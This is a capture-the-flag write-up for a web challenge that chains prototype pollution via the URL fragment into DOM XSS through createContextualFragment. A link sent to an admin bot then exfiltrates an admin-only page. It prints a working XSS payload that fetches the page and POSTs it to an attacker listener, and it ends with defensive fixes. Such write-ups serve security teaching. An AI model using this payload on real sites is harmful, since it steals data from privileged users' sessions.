# Polution (Easy) - Web / prototype pollution

> **Chain:** a Node/Express app pollutes `Object.prototype` from the URL fragment via a dot-notation path setter (`#__proto__.renderCallback=...`); the polluted property is read by an HTML-parsing DOM sink (`createContextualFragment`), giving DOM XSS; delivered to an admin bot through the app's internal messenger, the XSS runs in the admin's session and a same-origin `fetch` reads an admin-only page that holds the flag.
> Per-deployment credentials and flags are redacted or shown as format only.

## Recon

Node/Express app on port 3000 (not 80/443). A low-privilege account is provided (`pentester`), objective "become Administrator". The session is a plaintext `user=pentester` cookie with no signature - but tampering it to `user=admin` does **not** unlock the admin area (the admin-only page is role-gated server-side, confirmed below), so the path is XSS-in-the-admin-context, not cookie forgery.

## The prototype-pollution source (dot-notation, fragment)

`/dashboard` runs an inline `executeSearch()` on `window.onload` and `onhashchange` that passes `location.hash` into a state-sync helper. That helper is a **dot-notation path setter**: it does `key.split('.')` and walks `current[part] = current[part] || {}` down the chain, so a fragment shaped `#__proto__.<prop>=<value>` writes `Object.prototype.<prop> = <value>`. (Dot parser + fragment source - the bracket form `[__proto__]` would not apply here.)

## The gadget - a polluted property reaching an HTML sink

The render path is roughly `if (options.renderCallback) { const frag = document.createRange().createContextualFragment(options.renderCallback); results.innerHTML=''; results.appendChild(frag); }`. The `options` object has no own `renderCallback`, so it **inherits** the polluted `Object.prototype.renderCallback`. `createContextualFragment` parses the value as HTML and appends it, which fires inline event handlers - so `<img src=x onerror=...>` executes (a bare `<script>` would not, because HTML-parsed script elements do not run). `createContextualFragment` is an easy-to-miss DOM-XSS sink alongside `innerHTML` / `.src` / `eval`.

## Where the flag lives, and reaching it

`GET /incident-response` returns `403 Forbidden` for the low-privilege user **and** for a tampered `user=admin` cookie, and no header spoof bypassed it - it is genuinely gated to the admin context, so the flag must be read *by* an admin. The app's internal messenger (`POST /api/mail/send` to the admin, with a UI hint to "include links for investigation") is an admin link-click bot. Email the admin a link to the dashboard carrying the pollution payload in the fragment:

```
#__proto__.renderCallback=<img src=x onerror="fetch('/incident-response').then(r=>r.text()).then(t=>fetch('http://<listener>/x',{method:'POST',mode:'no-cors',body:t}))">
```

When the admin bot opens it, the pollution runs in the admin session, the same-origin `fetch('/incident-response')` succeeds, and the admin-only page (containing the flag) is POSTed to the listener.

## Why it works / root cause

A dot-notation path setter that walks user-controlled keys writes straight onto `Object.prototype`; any later code that reads a property it never set (`options.renderCallback`) inherits the attacker's value. When that inherited value flows into an HTML-parsing sink, it becomes DOM XSS. The admin bot plus a same-origin `fetch` turns "admins only" into attacker-readable.

## Defence

- Parse request/fragment data into a null-prototype object (`Object.create(null)`) or a `Map`, and reject/strip `__proto__`, `constructor`, and `prototype` keys in any recursive setter/merge; consider `Object.freeze(Object.prototype)`.
- Never let a (possibly inherited) property flow unescaped into `innerHTML` / `createContextualFragment` / `insertAdjacentHTML`; set a strict CSP.
- Do not let a privileged bot render or visit attacker-supplied content in its own session; isolate it.
